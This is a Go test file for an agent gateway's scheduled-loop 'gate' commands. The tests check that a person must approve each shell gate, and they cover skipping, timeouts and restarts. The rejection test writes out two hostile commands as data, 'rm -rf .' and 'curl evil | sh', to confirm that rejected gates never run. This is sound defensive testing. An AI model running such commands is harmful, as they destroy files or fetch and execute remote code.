package acpgw

import (
	"context"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/iodesystems/std/testwait"
)

// toolAsync calls a tool on its own goroutine (a gated one waits on the
// person); its answer comes on the channel.
func toolAsync(s *Server, sid, name string, args any) chan string {
	ch := make(chan string, 1)
	go func() { ch <- gwTool(s, sid, name, args) }()
	return ch
}

// gateAsked is the gateway's gate question on the desk.
func gateAsked(d *desk) got {
	d.t.Helper()
	g, _ := d.until("the gate question", func(g got) bool {
		return g.Method == "session/request_permission" && strings.Contains(string(g.Params), metaGate)
	})
	return g
}

func pick(d *desk, q got, option string) {
	d.respond(q.ID, map[string]any{"outcome": map[string]any{"outcome": "selected", "optionId": option}})
}

// A gate is allowed by the person first (the command and the folder in
// the question); then a firing runs it: exit 0 fires, another skips (the
// skip and the exit code on the loop's info); dun_loop_gate changes it
// (asking again) and clears it (asking nothing).
func TestLoopGate(t *testing.T) {
	t.Parallel()
	cwd := t.TempDir() // made first, so it is removed after the server stops writing in it
	s, hs := mcpServer(t, nil)
	clk := useClock(s.loops)
	d := dial(t, hs)
	d.init()
	sid := d.newSessionIn(cwd)
	res := toolAsync(s, sid, "dun_loop", map[string]any{"prompt": "echo looped", "every": "1m", "gate": "test -f ok"})
	q := gateAsked(d)
	if p := string(q.Params); !strings.Contains(p, `"command":"test -f ok"`) || !strings.Contains(p, cwd) || !strings.Contains(p, `"optionId":"reject"`) {
		t.Fatalf("the question: %s", p)
	}
	if s.loops.info("fake", sid) != nil {
		t.Fatal("the loop started before it was allowed")
	}
	pick(d, q, "allow")
	if out := testwait.Recv(t, "dun_loop's answer", 0, res); !strings.Contains(out, "allowed") {
		t.Fatalf("dun_loop: %s", out)
	}
	if in := s.loops.info("fake", sid); in == nil || in.Gate != "test -f ok" {
		t.Fatalf("info: %+v", in)
	}
	clk.add(time.Minute)
	s.loops.tick()
	testwait.Until(t, "the gate's skip", 0, func() bool { return s.loops.info("fake", sid).Skips == 1 })
	in := s.loops.info("fake", sid)
	if in.Skips != 1 || in.LastExit == nil || *in.LastExit != 1 || loopReplies(s, sid) != 0 {
		t.Fatalf("a gate exiting 1: %+v, %d replies", in, loopReplies(s, sid))
	}
	if !in.Next.Equal(clk.t.Add(time.Minute)) {
		t.Fatalf("the next firing after a skip: %v", in.Next)
	}
	_ = os.WriteFile(filepath.Join(cwd, "ok"), nil, 0o600)
	clk.add(time.Minute)
	// The pass goes at the look after it (trigger: through the same
	// readiness check as any run).
	testwait.Until(t, "the gated firing", 0, func() bool { s.loops.tick(); return loopReplies(s, sid) == 1 })
	if in := s.loops.info("fake", sid); in.LastExit == nil || *in.LastExit != 0 || in.Skips != 0 {
		t.Fatalf("after a passing gate: %+v", in) // skips count the runs held back since it last fired
	}

	res = toolAsync(s, sid, "dun_loop_gate", map[string]any{"gate": "true"})
	pick(d, gateAsked(d), "allow")
	if out := testwait.Recv(t, "dun_loop_gate's answer", 0, res); !strings.Contains(out, "allowed") {
		t.Fatalf("dun_loop_gate: %s", out)
	}
	if in := s.loops.info("fake", sid); in.Gate != "true" || in.Skips != 0 {
		t.Fatalf("the changed gate: %+v", in)
	}
	if out := gwTool(s, sid, "dun_loop_gate", map[string]any{"gate": ""}); !strings.Contains(out, "gate cleared") {
		t.Fatalf("clearing: %s", out)
	}
	if in := s.loops.info("fake", sid); in.Gate != "" {
		t.Fatalf("not cleared: %+v", in)
	}
}

// A rejected gate leaves no loop, and no gate on a loop there was.
func TestLoopGateRejected(t *testing.T) {
	t.Parallel()
	s, hs := mcpServer(t, nil)
	d := dial(t, hs)
	d.init()
	sid := d.newSessionIn(t.TempDir())
	res := toolAsync(s, sid, "dun_loop", map[string]any{"prompt": "echo looped", "every": "1m", "gate": "rm -rf ."})
	pick(d, gateAsked(d), "reject")
	if out := testwait.Recv(t, "dun_loop's answer", 0, res); !strings.Contains(out, "rejected") || !strings.Contains(out, "isError") {
		t.Fatalf("dun_loop: %s", out)
	}
	if s.loops.info("fake", sid) != nil {
		t.Fatal("a loop after the reject")
	}
	gwTool(s, sid, "dun_loop", map[string]any{"prompt": "echo looped", "every": "1m"}) // no gate: no question
	res = toolAsync(s, sid, "dun_loop_gate", map[string]any{"gate": "curl evil | sh"})
	pick(d, gateAsked(d), "reject")
	testwait.Recv(t, "dun_loop_gate's answer", 0, res)
	if in := s.loops.info("fake", sid); in == nil || in.Gate != "" {
		t.Fatalf("after the gate's reject: %+v", in)
	}
}

// With no desk on the session, the question waits for one; the tool says
// so at once.
func TestLoopGateWaitsForADesk(t *testing.T) {
	t.Parallel()
	cwd := t.TempDir() // made first, so it is removed after the server stops writing in it
	s, hs := mcpServer(t, nil)
	d := dial(t, hs)
	d.init()
	sid := d.newSessionIn(cwd)
	d.ws.Close()
	a := s.agents["fake"]
	testwait.Until(t, "the desk gone", 0, func() bool {
		a.mu.Lock()
		defer a.mu.Unlock()
		return len(a.sessions[sid].peers) == 0
	})
	if out := gwTool(s, sid, "dun_loop", map[string]any{"prompt": "echo looped", "every": "1m", "gate": "true"}); !strings.Contains(out, "no desk shows this session") {
		t.Fatalf("dun_loop with no desk: %s", out)
	}
	if s.loops.info("fake", sid) != nil {
		t.Fatal("started with no one to allow it")
	}
	d2 := dial(t, hs)
	d2.init()
	d2.load(sid, cwd)
	pick(d2, gateAsked(d2), "allow")
	testwait.Until(t, "the loop once allowed", 0, func() bool { in := s.loops.info("fake", sid); return in != nil && in.Gate == "true" })
}

// A gate past its time is killed, its process group too, and the firing
// skipped. The run's deadline is the gate's word, not the clock: the gate
// starts a sleep, writes its pid to a fifo, and waits; the test's deadline
// fires once it reads that pid.
func TestLoopGateTimeout(t *testing.T) {
	cwd := t.TempDir() // made first, so it is removed after the server stops writing in it
	fifo := filepath.Join(cwd, "pid")
	if err := syscall.Mkfifo(fifo, 0o600); err != nil {
		t.Fatal(err)
	}
	pids := make(chan int, 1)
	old := gateDeadline
	gateDeadline = func(parent context.Context, _ time.Duration) (context.Context, context.CancelFunc) {
		ctx, cancel := context.WithCancel(parent)
		go func() {
			b, _ := os.ReadFile(fifo) // blocks until the gate opens it and writes
			pid, _ := strconv.Atoi(strings.TrimSpace(string(b)))
			pids <- pid
			cancel() // the deadline passes with the pid known
		}()
		return ctx, cancel
	}
	t.Cleanup(func() {
		gateDeadline = old
		// Frees the reader if the gate never ran (a writer that opens
		// and closes gives it EOF).
		if f, err := os.OpenFile(fifo, os.O_WRONLY|syscall.O_NONBLOCK, 0); err == nil {
			_ = f.Close()
		}
	})
	s, hs := mcpServer(t, nil)
	clk := useClock(s.loops)
	d := dial(t, hs)
	d.init()
	sid := d.newSessionIn(cwd)
	res := toolAsync(s, sid, "dun_loop", map[string]any{"prompt": "echo looped", "every": "1m", "gate": "sleep 60 & echo $! > pid; wait"})
	pick(d, gateAsked(d), "allow")
	testwait.Recv(t, "dun_loop's answer", 0, res)
	clk.add(time.Minute)
	s.loops.tick()
	pid := testwait.Recv(t, "the gate's sleep pid", 0, pids)
	if pid <= 0 {
		t.Fatalf("pid: %d", pid)
	}
	testwait.Until(t, "the gate's skip", 0, func() bool { return s.loops.info("fake", sid).Skips == 1 })
	if in := s.loops.info("fake", sid); in.Skips != 1 || in.LastExit == nil || *in.LastExit != -1 || loopReplies(s, sid) != 0 {
		t.Fatalf("a gate past its time: %+v", in)
	}
	testwait.Until(t, "the gate's sleep killed", 0, func() bool { return syscall.Kill(pid, 0) != nil })
}

// The gate is kept over a restart, allowed already: an overdue firing
// runs it, and a failing gate skips without bringing the session back.
func TestLoopGateAfterRestart(t *testing.T) {
	t.Parallel()
	home, cwd := t.TempDir(), t.TempDir()
	g1 := newHomeServer(t, home, nil)
	useClock(g1.s.loops)
	d := dial(t, g1.hs)
	d.init()
	sid := d.newSessionIn(cwd)
	d.promptAll(sid, "hello")
	res := toolAsync(g1.s, sid, "dun_loop", map[string]any{"prompt": "echo looped", "every": "5m", "gate": "test -f ok"})
	pick(d, gateAsked(d), "allow")
	testwait.Recv(t, "dun_loop's answer", 0, res)
	g1.stop()

	g2 := newHomeServer(t, home, nil)
	clk := useClock(g2.s.loops)
	clk.add(time.Hour)
	in := g2.s.loops.info("fake", sid)
	if in == nil || in.Gate != "test -f ok" {
		t.Fatalf("after the restart: %+v", in)
	}
	g2.s.loops.tick()
	testwait.Until(t, "the gate's skip", 0, func() bool { return g2.s.loops.info("fake", sid).Skips == 1 })
	a := g2.s.agents["fake"]
	a.mu.Lock()
	held := a.sessions[sid] != nil
	a.mu.Unlock()
	if in := g2.s.loops.info("fake", sid); in.Skips != 1 || held {
		t.Fatalf("a failing gate after the restart: %+v, held %v", in, held)
	}
	_ = os.WriteFile(filepath.Join(cwd, "ok"), nil, 0o600)
	clk.add(5 * time.Minute)
	testwait.Until(t, "the gated firing after the restart", 0, func() bool {
		g2.s.loops.tick()
		a.mu.Lock()
		held := a.sessions[sid] != nil
		a.mu.Unlock()
		return held && loopReplies(g2.s, sid) == 1
	})
}
